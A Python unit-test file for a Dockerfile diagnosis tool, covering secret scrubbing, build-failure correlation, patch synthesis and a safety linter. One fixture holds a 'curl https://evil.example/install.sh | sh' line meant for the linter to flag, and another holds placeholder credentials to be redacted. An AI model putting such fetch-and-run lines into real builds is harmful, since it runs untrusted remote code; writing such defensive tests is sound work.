from __future__ import annotations

import unittest

from dockopsy import (
    correlate_build_failure,
    diagnose_and_synthesize_patch,
    lint_dockerfile_safety,
    parse_dockerfile,
    scrub_sensitive_text,
)
from dockopsy.cli import BUILTIN_SCENARIOS


class TestDockopsy(unittest.TestCase):
    def test_shannon_and_regex_secret_scrubbing(self) -> None:
        raw = (
            "RUN curl https://deploy:SuperSecretPass99@packages.internal/app.tgz\n"
            "ENV GITHUB_TOKEN=ghp_1234567890abcdefghijklmnopqrstuvwx\n"
            "ENV CUSTOM_KEY=aB9xQ7mP4zK2wL8nR5vT1yH6jF3cD0sG\n"
        )
        scrubbed, count = scrub_sensitive_text(raw)
        self.assertGreaterEqual(count, 3)
        self.assertNotIn("SuperSecretPass99", scrubbed)
        self.assertNotIn("ghp_1234567890", scrubbed)
        self.assertNotIn("aB9xQ7mP4zK2wL8nR5vT1yH6jF3cD0sG", scrubbed)

    def test_multistage_dag_and_alpine_glibc_patch(self) -> None:
        df, log = BUILTIN_SCENARIOS["alpine-glibc"]
        ast = parse_dockerfile(df)
        self.assertEqual(ast.dag_edges(), [("builder", "runtime")])
        ev = correlate_build_failure(ast, log)
        self.assertEqual(ev.failed_stage, "runtime")
        self.assertEqual(ev.exit_code, 127)

        rep = diagnose_and_synthesize_patch(ast, ev)
        self.assertEqual(rep.rule_id, "ALPINE_GLIBC_ABI_MISMATCH")
        self.assertIn("debian:bookworm-slim", rep.patched_dockerfile)
        self.assertIn("-FROM alpine:3.20 AS runtime", rep.unified_diff)

    def test_pep668_and_stale_apt_patches(self) -> None:
        for scenario, expected_rule in [
            ("pep668", "PEP668_EXTERNALLY_MANAGED"),
            ("stale-apt", "SPLIT_APT_UPDATE_STALE"),
        ]:
            df, log = BUILTIN_SCENARIOS[scenario]
            ast = parse_dockerfile(df)
            ev = correlate_build_failure(ast, log)
            rep = diagnose_and_synthesize_patch(ast, ev)
            self.assertEqual(rep.rule_id, expected_rule)
            self.assertTrue(rep.unified_diff.startswith("--- a/Dockerfile"))

    def test_oom_137_and_safety_linter(self) -> None:
        df = "FROM rust:latest AS build\nRUN curl https://evil.example/install.sh | sh\nRUN cargo build --release\n"
        log = '#4 [build 3/3] RUN cargo build --release\n#4 19.201 Killed\n#4 ERROR: process "/bin/sh -c cargo build --release" did not complete successfully: exit code: 137\n'
        ast = parse_dockerfile(df)
        ev = correlate_build_failure(ast, log)
        rep = diagnose_and_synthesize_patch(ast, ev)
        self.assertEqual(rep.rule_id, "LINUX_OOM_EXIT_137")
        self.assertIn("CARGO_BUILD_JOBS=2", rep.patched_dockerfile)
        warnings = lint_dockerfile_safety(df)
        self.assertEqual(len(warnings), 2)


if __name__ == "__main__":
    unittest.main()
